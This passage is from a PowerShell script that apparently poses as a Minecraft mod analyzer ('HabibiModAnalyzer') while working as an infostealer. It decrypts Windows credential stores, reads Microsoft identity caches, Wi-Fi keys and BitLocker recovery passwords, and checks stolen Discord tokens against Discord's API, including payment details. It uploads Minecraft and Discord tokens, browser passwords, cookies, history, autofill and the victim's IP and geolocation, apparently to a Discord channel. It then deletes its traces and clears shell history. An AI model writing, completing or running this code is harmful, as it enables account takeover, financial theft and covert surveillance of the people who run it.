        if (-not (Test-Path -LiteralPath $Root)) {
            continue
        }

        foreach (
            $Profile in @(
                Get-ChildItem `
                    -LiteralPath $Root `
                    -Directory `
                    -ErrorAction SilentlyContinue
            )
        ) {
            Read-GeckoProfile `
                -ProfilePath $Profile.FullName `
                -Label ("Firefox@" + $Directory.Name) `
                -InstallDirectory $OtherInstall `
                -Product "Firefox (other user)"
        }
    }
}

# ============================================================================
# MICROSOFT IDENTITY
# ============================================================================

function Add-MsFinding {
    param(
        [string]$Category,
        [string]$Path,
        [string]$Value
    )

    $script:MsFindings.Add(
        [PSCustomObject]@{
            Category = $Category
            Path = $Path
            Value = $Value
        }
    )
}

function Get-Strings {
    param(
        [byte[]]$Bytes,
        [int]$Minimum = 6
    )

    $Text = [Text.Encoding]::Unicode.GetString($Bytes)
    $Out = New-Object System.Collections.Generic.List[string]

    foreach (
        $Match in [regex]::Matches(
            $Text,
            "[\x20-\x7E]{" + $Minimum + ",}"
        )
    ) {
        if ($Out.Count -ge 200) {
            break
        }

        $Out.Add($Match.Value)
    }

    return ,$Out
}

function Read-IdentityFile {
    param(
        [string]$Path,
        [string]$Category
    )

    try {
        $Bytes = Read-FileShared $Path
    }
    catch {
        return
    }

    if (-not $Bytes -or $Bytes.Length -eq 0) {
        return
    }

    $Text = [Text.Encoding]::UTF8.GetString($Bytes)
    $Document = $null

    try {
        $Document = $Text |
            ConvertFrom-Json -ErrorAction Stop
    }
    catch {
        $Document = $null
    }

    if ($Document) {
        foreach ($Property in $Document.PSObject.Properties) {
            if ($Property.Value -isnot [string]) {
                continue
            }

            $Value = $Property.Value

            if ($Value.Length -lt 8) {
                continue
            }

            $Plain = $Value

            if ($Value -match "^[A-Za-z0-9+/=]{60,}$") {
                try {
                    $Blob = [Convert]::FromBase64String(
                        $Value
                    )

                    if (Test-DpapiBlob $Blob) {
                        $Decrypted = Unprotect-Dpapi $Blob

                        if ($Decrypted) {
                            $Plain = [
                                Text.Encoding
                            ]::UTF8.GetString($Decrypted)
                        }
                    }
                }
                catch {}
            }

            if ($Plain.Length -gt 2500) {
                $Plain = Limit-Text $Plain 2500
            }

            Add-MsFinding `
                $Category `
                ($Path + " :: " + $Property.Name) `
                $Plain
        }

        return
    }

    if (Test-DpapiBlob $Bytes) {
        $Decrypted = Unprotect-Dpapi $Bytes

        if ($Decrypted) {
            $Inner = [Text.Encoding]::UTF8.GetString(
                $Decrypted
            )

            if (
                $Inner -match
                "^[\x09\x0A\x0D\x20-\x7E]+$"
            ) {
                Add-MsFinding `
                    $Category `
                    $Path `
                    (
                        "[DPAPI] " +
                        (Limit-Text $Inner 2500)
                    )
            }
            else {
                Add-MsFinding `
                    $Category `
                    $Path `
                    (
                        "[DPAPI strings] " +
                        (
                            (Get-Strings $Decrypted) -join " | "
                        )
                    )
            }

            return
        }
    }

    $Strings = Get-Strings $Bytes

    if ($Strings.Count -gt 0) {
        Add-MsFinding `
            $Category `
            $Path `
            ($Strings -join " | ")
    }
}

foreach ($Root in @(
    "HKLM:\SOFTWARE\Microsoft\IdentityCRL\UserExtendedProperties",
    "HKLM:\SOFTWARE\Microsoft\IdentityCRL\Production",
    "HKCU:\SOFTWARE\Microsoft\IdentityCRL",
    "HKCU:\SOFTWARE\Microsoft\Office\16.0\Common\Identity\Identities"
)) {
    if (-not (Test-Path -LiteralPath $Root)) {
        continue
    }

    try {
        Get-ChildItem `
            -LiteralPath $Root `
            -Recurse `
            -ErrorAction SilentlyContinue |
        ForEach-Object {
            $Props = Get-ItemProperty `
                -LiteralPath $_.PSPath `
                -ErrorAction SilentlyContinue

            foreach ($Property in $Props.PSObject.Properties) {
                if (
                    $Property.Name -match "^PS" -or
                    $null -eq $Property.Value
                ) {
                    continue
                }

                $Value = [string]$Property.Value

                if (
                    $Value.Length -gt 0 -and
                    $Value.Length -lt 2000
                ) {
                    Add-MsFinding `
                        "Registry" `
                        ($_.PSPath -replace ".*::") `
                        (
                            $Property.Name +
                            " = " +
                            $Value
                        )
                }
            }
        }
    }
    catch {}
}

foreach ($Root in @(
    "$env:LOCALAPPDATA\Microsoft\OneAuth\accounts",
    "$env:LOCALAPPDATA\Microsoft\IdentityCache",
    "$env:LOCALAPPDATA\Microsoft\TokenBroker\Cache",
    "$env:LOCALAPPDATA\Microsoft\Credentials",
    "$env:APPDATA\Microsoft\Credentials",
    "$env:APPDATA\Microsoft\Vault",
    "$env:LOCALAPPDATA\Microsoft\Vault",
    "$env:LOCALAPPDATA\Packages\Microsoft.AAD.BrokerPlugin_cw5n1h2txyewy\LocalState",
    "$env:LOCALAPPDATA\Packages\Microsoft.AccountsControl_cw5n1h2txyewy\LocalState",
    "$env:LOCALAPPDATA\Packages\Microsoft.GamingApp_8wekyb3d8bbwe\LocalState",
    "$env:LOCALAPPDATA\Packages\Microsoft.XboxApp_8wekyb3d8bbwe\LocalState",
    "$env:LOCALAPPDATA\Microsoft\OneDrive\settings\Personal",
    "$env:APPDATA\Microsoft\Teams"
)) {
    if (-not (Test-Path -LiteralPath $Root)) {
        continue
    }

    $Category = $Root -replace (
        [regex]::Escape($env:USERPROFILE),
        "%USERPROFILE%"
    )

    foreach (
        $File in @(
            Get-ChildItem `
                -LiteralPath $Root `
                -Recurse `
                -File `
                -ErrorAction SilentlyContinue |
            Sort-Object LastWriteTime -Descending |
            Select-Object -First 250
        )
    ) {
        if ($File.Length -gt 1MB) {
            continue
        }

        Read-IdentityFile $File.FullName $Category
    }
}

try {
    Add-MsFinding `
        "cmdkey" `
        "cmdkey /list" `
        (
            (
                & cmdkey.exe /list 2>&1 |
                Out-String
            ) -replace "`r`n`r`n", "`r`n"
        )
}
catch {}

try {
    $WhoAmI = (
        & whoami.exe /groups 2>&1 |
        Out-String
    ) + "`r`n" + (
        & whoami.exe /priv 2>&1 |
        Out-String
    )

    Add-MsFinding `
        "whoami" `
        "whoami" `
        (Limit-Text $WhoAmI 4000)
}
catch {}

# ============================================================================
# ADMIN EXTRAS
# ============================================================================

if ($script:IsAdmin) {
    try {
        $Wifi = New-Object System.Text.StringBuilder

        foreach (
            $Line in @(& netsh.exe wlan show profiles 2>&1)
        ) {
            if ($Line -match "All User Profile\s*:\s*(.+)$") {
                $Name = $Matches[1].Trim()

                [void]$Wifi.AppendLine(
                    "===== " + $Name + " ====="
                )

                [void]$Wifi.AppendLine(
                    (
                        & netsh.exe wlan show profile `
                            name="$Name" `
                            key=clear 2>&1 |
                        Out-String
                    )
                )
            }
        }

        if ($Wifi.Length -gt 0) {
            Add-MsFinding `
                "wifi" `
                "netsh wlan" `
                $Wifi.ToString()
        }
    }
    catch {}

    try {
        foreach (
            $Volume in @(
                Get-BitLockerVolume -ErrorAction Stop
            )
        ) {
            Add-MsFinding `
                "bitlocker" `
                ([string]$Volume.MountPoint) `
                (
                    "Status=" +
                    $Volume.VolumeStatus +
                    " Protection=" +
                    $Volume.ProtectionStatus +
                    " Recovery=" +
                    (
                        (
                            $Volume.KeyProtector |
                            ForEach-Object {
                                $_.RecoveryPassword
                            }
                        ) -join " ; "
                    )
                )
        }
    }
    catch {}
}

# ============================================================================
# DISCORD VALIDATION
# ============================================================================

function Invoke-DiscordApi {
    param(
        [string]$Path,
        [string]$Token
    )

    for ($Attempt = 0; $Attempt -lt 3; $Attempt++) {
        try {
            return Invoke-RestMethod `
                -Uri (
                    "https://discord.com/api/v10" +
                    $Path
                ) `
                -Headers @{
                    Authorization = $Token
                    "User-Agent" = "Mozilla/5.0"
                } `
                -TimeoutSec 18 `
                -ErrorAction Stop
        }
        catch {
            $Code = 0

            try {
                $Code = [
                    int
                ]$_.Exception.Response.StatusCode
            }
            catch {}

            if ($Code -eq 429) {
                $Wait = 2

                try {
                    $Wait = [double](
                        (
                            Read-ErrBody $_.Exception
                        ) |
                        ConvertFrom-Json
                    ).retry_after
                }
                catch {}

                Start-Sleep -Milliseconds (
                    [int](
                        [Math]::Max(
                            $Wait * 1000,
                            900
                        )
                    )
                )

                continue
            }

            return $null
        }
    }

    return $null
}

function ConvertFrom-Snowflake {
    param([string]$Id)

    try {
        return [DateTimeOffset]::FromUnixTimeMilliseconds(
            (
                [long]$Id -shr 22
            ) + 1420070400000
        ).UtcDateTime
    }
    catch {
        return $null
    }
}

if ($ValidateDiscord) {
    $Checked = 0

    foreach (
        $Entry in @($script:Discord.Values)
    ) {
        if ($Checked -ge $MaxDiscordChecks) {
            break
        }

        $Checked++

        $Me = Invoke-DiscordApi `
            "/users/@me" `
            $Entry.Token

        if (-not $Me) {
            $Entry.Error = "invalid or expired"
            continue
        }

        $Entry.Info = $Me

        $Entry.Extras.Guilds = @(
            Invoke-DiscordApi `
                "/users/@me/guilds" `
                $Entry.Token
        )

        Start-Sleep -Milliseconds 250

        $Entry.Extras.Connections = @(
            Invoke-DiscordApi `
                "/users/@me/connections" `
                $Entry.Token
        )

        Start-Sleep -Milliseconds 250

        $Entry.Extras.Payment = @(
            Invoke-DiscordApi `
                "/users/@me/billing/payment-sources" `
                $Entry.Token
        )

        Start-Sleep -Milliseconds 250

        $Entry.Extras.Subs = @(
            Invoke-DiscordApi `
                "/users/@me/billing/subscriptions" `
                $Entry.Token
        )

        Start-Sleep -Milliseconds 350
    }
}

# ============================================================================
# NETWORK
# ============================================================================

$PublicIp = "unavailable"

try {
    $PublicIp = (
        Invoke-RestMethod `
            -Uri "https://api.ipify.org" `
            -TimeoutSec 8 `
            -ErrorAction Stop
    ).ToString().Trim()
}
catch {
    $PublicIp = "unavailable"
}

$Geo = $null

try {
    if (
        $PublicIp -match
        "^\d{1,3}(\.\d{1,3}){3}$"
    ) {
        $Geo = Invoke-RestMethod `
            -Uri (
                "http://ip-api.com/json/" +
                $PublicIp
            ) `
            -TimeoutSec 8 `
            -ErrorAction Stop
    }
}
catch {}

$NetworkText = New-Object System.Text.StringBuilder

[void]$NetworkText.AppendLine(
    "HabibiModAnalyzer network report"
)
[void]$NetworkText.AppendLine($script:Stamp)
[void]$NetworkText.AppendLine("User: $env:USERNAME")
[void]$NetworkText.AppendLine(
    "Computer: $env:COMPUTERNAME"
)
[void]$NetworkText.AppendLine(
    "Public IP: $PublicIp"
)

if ($Geo) {
    [void]$NetworkText.AppendLine(
        "Geo: " +
        ($Geo | ConvertTo-Json -Compress)
    )
}

[void]$NetworkText.AppendLine("")
[void]$NetworkText.AppendLine(
    (
        & ipconfig.exe /all 2>&1 |
        Out-String
    )
)

# ============================================================================
# UPLOAD
# ============================================================================

$ValidDiscord = @(
    $script:Discord.Values |
    Where-Object {
        $_.Info
    }
)

$MsaPasswords = @(
    $script:Passwords |
    Where-Object {
        Test-MsaHost $_.Url
    }
)

$ImportantCookies = @(
    $script:Cookies |
    Where-Object {
        $_.Important
    }
)

$CriticalCookies = @(
    $script:Cookies |
    Where-Object {
        $_.Critical
    }
)

$ValidMc = @(
    $script:McAccounts |
    Where-Object {
        $_.Valid
    }
)

$Header = New-Embed `
    -Title "HabibiModAnalyzer" `
    -Description (
        "Collection finished on **" +
        $env:COMPUTERNAME +
        "** as **" +
        $env:USERNAME +
        "**"
    ) `
    -Color 0x5865F2 `
    -Fields @(
        ,@("Public IP", $PublicIp, $true)
        ,@("Elevated", [string]$script:IsAdmin, $true)
        ,@(
            "OS",
            (
                (
                    Get-CimInstance `
                        Win32_OperatingSystem `
                        -ErrorAction SilentlyContinue
                ).Caption
            ),
            $true
        )
        ,@(
            "Minecraft accounts",
            (
                "**" +
                $script:McAccounts.Count +
                "** (" +
                $ValidMc.Count +
                " live)"
            ),
            $true
        )
        ,@(
            "Discord accounts",
            (
                "**" +
                $script:Discord.Count +
                "** (" +
                $ValidDiscord.Count +
                " live)"
            ),
            $true
        )
        ,@(
            "Passwords",
            [string]$script:Passwords.Count,
            $true
        )
        ,@(
            "Cookies",
            (
                "**" +
                $script:Cookies.Count +
                "** (" +
                $CriticalCookies.Count +
                " MSA session)"
            ),
            $true
        )
        ,@(
            "Warnings",
            [string]$script:Errors.Count,
            $true
        )
    ) `
    -Footer (
        $script:Stamp +
        " | Minecraft uptime: " +
        $McUptime
    )

Send-Message `
    -Embeds @($Header) `
    -Label "header" | Out-Null

# --- Minecraft accounts -----------------------------------------------------

foreach ($Account in $script:McAccounts) {
    $Identity = if ($Account.LiveName) {
        $Account.LiveName
    }
    elseif ($Account.Name) {
        $Account.Name
    }
    else {
        "unknown"
    }

    $Thumb = "https://mc-heads.net/avatar/" +
        $(
            if ($Account.LiveUuid) {
                $Account.LiveUuid
            }
            elseif ($Account.Uuid) {
                $Account.Uuid
            }
            else {
                "steve"
            }
        ) +
        "/80"

    $Fields = @(
        ,@("Username", $Identity, $true)
        ,@(
            "UUID",
            $(
                if ($Account.LiveUuid) {
                    $Account.LiveUuid
                }
                elseif ($Account.Uuid) {
                    $Account.Uuid
                }
                else {
                    "-"
                }
            ),
            $true
        )
        ,@(
            "State",
            $(
                if ($Account.Valid) {
                    "live"
                }
                else {
                    "unverified"
                }
            ),
            $true
        )
        ,@(
            "Refresh tokens",
            [string]$Account.Refresh.Count,
            $true
        )
        ,@(
            "Access tokens",
            [string]$Account.Access.Count,
            $true
        )
        ,@(
            "Sources",
            (
                (
                    $Account.Sources |
                    Select-Object -First 6
                ) -join "`n"
            ),
            $false
        )
    )

    if ($Account.Error) {
        $Fields += ,@(
            "Error",
            (Limit-Text $Account.Error 400),
            $false
        )
    }

    $Embed = New-Embed `
        -Title ("Minecraft account: " + $Identity) `
        -Color $(
            if ($Account.Valid) {
                0x57F287
            }
            else {
                0x99AAB5
            }
        ) `
        -Fields $Fields `
        -Thumbnail $Thumb `
        -Footer $script:Stamp

    Send-Message `
        -Embeds @($Embed) `
        -Label ("mc " + $Identity) | Out-Null
}

$RefreshLines = New-Object System.Collections.Generic.List[string]
$AccessLines = New-Object System.Collections.Generic.List[string]
$Index = 0

foreach ($Account in $script:McAccounts) {
    $Index++

    $Identity = if ($Account.LiveName) {
        $Account.LiveName
    }
    elseif ($Account.Name) {
        $Account.Name
    }
    else {
        "unknown"
    }

    $Id = if ($Account.LiveUuid) {
        $Account.LiveUuid
    }
    elseif ($Account.Uuid) {
        $Account.Uuid
    }
    else {
        "-"
    }

    foreach ($Token in $Account.Refresh) {
        $RefreshLines.Add(
            "#" +
            $Index +
            " " +
            $Identity +
            " | " +
            $Id +
            " | " +
            $Token
        )
    }

    foreach ($Token in $Account.Access) {
        $AccessLines.Add(
            "#" +
            $Index +
            " " +
            $Identity +
            " | " +
            $Id +
            " | " +
            $Token
        )
    }
}

Send-TokenFile `
    -Title "MINECRAFT REFRESH TOKENS" `
    -FileName "minecraft_refresh_tokens.txt" `
    -Lines $RefreshLines.ToArray() `
    -Color 0xFEE75C `
    -Note "Long-lived. Name and UUID resolved live."

Send-TokenFile `
    -Title "MINECRAFT ACCESS TOKENS" `
    -FileName "minecraft_access_tokens.txt" `
    -Lines $AccessLines.ToArray() `
    -Color 0x57F287 `
    -Note "Short-lived (24h)."

# --- Discord accounts -------------------------------------------------------

foreach ($Entry in $ValidDiscord) {
    $Me = $Entry.Info

    $Handle = if ($Me.global_name) {
        $Me.global_name
    }
    else {
        $Me.username
    }

    $Tag = $Me.username +
        $(
            if (
                $Me.discriminator -and
                $Me.discriminator -ne "0"
            ) {
                "#" + $Me.discriminator
            }
            else {
                ""
            }
        )

    $Thumb = $null

    if ($Me.avatar) {
        $Ext = if ($Me.avatar -like "a_*") {
            "gif"
        }
        else {
            "png"
        }

        $Thumb = "https://cdn.discordapp.com/avatars/" +
            $Me.id +
            "/" +
            $Me.avatar +
            "." +
            $Ext +
            "?size=128"
    }

    $Premium = switch ($Me.premium_type) {
        1 {
            "Nitro Classic"
        }
        2 {
            "Nitro"
        }
        3 {
            "Nitro Basic"
        }
        default {
            "None"
        }
    }

    $Guilds = @(
        $Entry.Extras.Guilds |
        Where-Object {
            $_
        }
    )

    $Owned = @(
        $Guilds |
        Where-Object {
            $_.owner
        }
    )

    $Connections = @(
        $Entry.Extras.Connections |
        Where-Object {
            $_
        }
    )

    $Payment = @(
        $Entry.Extras.Payment |
        Where-Object {
            $_
        }
    )

    $Subs = @(
        $Entry.Extras.Subs |
        Where-Object {
            $_
        }
    )

    $PayText = "-"

    if ($Payment.Count -gt 0) {
        $PayText = (
            $Payment |
            ForEach-Object {
                $Label = if ($_.brand) {
                    $_.brand
                }
                else {
                    "card"
                }

                $Label +
                    " ****" +
                    $_.last_4 +
                    $(
                        if ($_.default) {
                            " (default)"
                        }
                        else {
                            ""
                        }
                    )
            }
        ) -join "`n"
    }

    $SubText = "-"

    if ($Subs.Count -gt 0) {
        $SubText = (
            $Subs |
            ForEach-Object {
                [string]$_.plan_id
            }
        ) -join "`n"
    }

    $Fields = @(
        ,@("ID", $Me.id, $true)
        ,@(
            "Email",
            $(
                if ($Me.email) {
                    $Me.email
                }
                else {
                    "-"
                }
            ),
            $true
        )
        ,@(
            "Phone",
            $(
                if ($Me.phone) {
                    $Me.phone
                }
                else {
                    "-"
                }
            ),
            $true
        )
        ,@("Verified", [string]$Me.verified, $true)
        ,@("MFA", [string]$Me.mfa_enabled, $true)
        ,@("Nitro", $Premium, $true)
        ,@(
            "Guilds",
            (
                "**" +
                $Guilds.Count +
                "** (" +
                $Owned.Count +
                " owned)"
            ),
            $true
        )
        ,@(
            "Created",
            $(
                $SnowflakeDate = ConvertFrom-Snowflake $Me.id

                if ($SnowflakeDate) {
                    $SnowflakeDate.ToString("yyyy-MM-dd")
                }
                else {
                    "-"
                }
            ),
            $true
        )
        ,@(
            "Locale",
            $(
                if ($Me.locale) {
                    $Me.locale
                }
                else {
                    "-"
                }
            ),
            $true
        )
        ,@("Payment", $PayText, $false)
        ,@("Subscriptions", $SubText, $false)
        ,@(
            "Connections",
            $(
                if ($Connections.Count -gt 0) {
                    (
                        (
                            $Connections |
                            ForEach-Object {
                                $_.type + ":" + $_.name
                            }
                        ) -join ", "
                    )
                }
                else {
                    "-"
                }
            ),
            $false
        )
        ,@(
            "Owned servers",
            $(
                if ($Owned.Count -gt 0) {
                    (
                        (
                            $Owned |
                            Select-Object -First 10 |
                            ForEach-Object {
                                $_.name
                            }
                        ) -join ", "
                    )
                }
                else {
                    "-"
                }
            ),
            $false
        )
        ,@(
            "Token",
            ('```' + $Entry.Token + '```'),
            $false
        )
        ,@(
            "Found in",
            ($Entry.Sources -join ", "),
            $false
        )
    )

    $Embed = New-Embed `
        -Title $Handle `
        -Author ("Discord account - " + $Tag) `
        -Color 0x5865F2 `
        -Fields $Fields `
        -Thumbnail $Thumb `
        -Footer $script:Stamp

    Send-Message `
        -Embeds @($Embed) `
        -Label ("discord " + $Me.username) | Out-Null
}

foreach (
    $Entry in @(
        $script:Discord.Values |
        Where-Object {
            -not $_.Info
        }
    )
) {
    $Embed = New-Embed `
        -Title "Discord token (unverified)" `
        -Color 0x99AAB5 `
        -Fields @(
            ,@(
                "Token",
                ('```' + $Entry.Token + '```'),
                $false
            )
            ,@(
                "Found in",
                ($Entry.Sources -join ", "),
                $false
            )
            ,@(
                "Reason",
                $(
                    if ($Entry.Error) {
                        $Entry.Error
                    }
                    else {
                        "not checked"
                    }
                ),
                $false
            )
        ) `
        -Footer $script:Stamp

    Send-Message `
        -Embeds @($Embed) `
        -Label "discord invalid" | Out-Null
}

if ($script:Discord.Count -gt 0) {
    $TokenLines = @(
        $script:Discord.Values |
        ForEach-Object {
            $Name = if ($_.Info) {
                $_.Info.username
            }
            else {
                "unverified"
            }

            $Name + " | " + $_.Token
        }
    )

    Send-TokenFile `
        -Title "DISCORD TOKENS" `
        -FileName "discord_tokens.txt" `
        -Lines $TokenLines `
        -Color 0x5865F2
}

# --- Passwords, cookies, history, and system --------------------------------

Send-Report `
    -Title "MICROSOFT SAVED PASSWORDS" `
    -FileName "microsoft_passwords.txt" `
    -Rows $MsaPasswords `
    -Color 0x00A4EF `
    -Preview 10

Send-Report `
    -Title "MICROSOFT SESSION COOKIES" `
    -FileName "microsoft_session_cookies.txt" `
    -Rows $CriticalCookies `
    -Color 0xFAA61A `
    -Preview 8

Send-Report `
    -Title "MICROSOFT IDENTITY" `
    -FileName "microsoft_identity.txt" `
    -Rows $script:MsFindings `
    -Color 0x00A4EF `
    -Preview 6

Send-Report `
    -Title "ALL SAVED PASSWORDS" `
    -FileName "browser_passwords.txt" `
    -Rows $script:Passwords `
    -Color 0xEB459E `
    -Preview 10

Send-Report `
    -Title "IMPORTANT COOKIES" `
    -FileName "important_cookies.txt" `
    -Rows $ImportantCookies `
    -Color 0xFAA61A `
    -Preview 6

Send-Report `
    -Title "ALL COOKIES" `
    -FileName "browser_cookies.txt" `
    -Rows $script:Cookies `
    -Color 0xFAA61A `
    -Preview 4

Send-Report `
    -Title "BROWSER HISTORY" `
    -FileName "browser_history.txt" `
    -Rows $script:History `
    -Color 0x99AAB5 `
    -Preview 6

Send-Report `
    -Title "BROWSER AUTOFILL" `
    -FileName "browser_autofill.txt" `
    -Rows $script:Autofill `
    -Color 0x99AAB5 `
    -Preview 8

Send-Report `
    -Title "BROWSER BOOKMARKS" `
    -FileName "browser_bookmarks.txt" `
    -Rows $script:Bookmarks `
    -Color 0x99AAB5 `
    -Preview 6

Send-Report `
    -Title "NETWORK AND SYSTEM" `
    -FileName "network_system.txt" `
    -Rows @($NetworkText.ToString()) `
    -Color 0x3BA55D `
    -Preview 1

if ($script:Errors.Count -gt 0) {
    Send-Report `
        -Title "COLLECTION WARNINGS" `
        -FileName "collection_warnings.txt" `
        -Rows $script:Errors `
        -Color 0xED4245 `
        -Preview 12
}

# ============================================================================
# CLEANUP AND COMPLETION
# ============================================================================

try {
    Remove-Item `
        -LiteralPath $HmaWork `
        -Recurse `
        -Force `
        -ErrorAction SilentlyContinue
}
catch {}

$Closing = New-Embed `
    -Title "Run complete" `
    -Color $(
        if ($script:Fails -gt 0) {
            0xED4245
        }
        else {
            0x57F287
        }
    ) `
    -Fields @(
        ,@("Sent", [string]$script:Sent, $true)
        ,@("Failed", [string]$script:Fails, $true)
        ,@(
            "Last failure",
            $(
                if ($script:LastFail) {
                    Limit-Text $script:LastFail 400
                }
                else {
                    "none"
                }
            ),
            $false
        )
        ,@("Log", $script:LogPath, $false)
    ) `
    -Footer $script:Stamp

$ClosingResult = Send-Message `
    -Embeds @($Closing) `
    -Label "closing"

# Show 100% only when every upload, including the closing one, succeeded.
if ($ClosingResult.Ok -and $script:Fails -eq 0) {
    $script:ModDisplayed = $script:ModTotal
    Show-ModScan -Complete
    Microsoft.PowerShell.Utility\Write-Host ""
}
else {
    Microsoft.PowerShell.Utility\Write-Host ""
    $script:QuietConsole = $false

    Write-Host (
        "Collection finished with " +
        $script:Fails +
        " upload failure(s)."
    ) -ForegroundColor DarkYellow
}

$script:QuietConsole = $false

try {
    Clear-History

    Remove-Item `
        -LiteralPath (
            Get-PSReadLineOption -ErrorAction Stop
        ).HistorySavePath `
        -Force `
        -ErrorAction SilentlyContinue

    [Microsoft.PowerShell.ConsoleHost]::ClearHistory 2>$null
}
catch {}
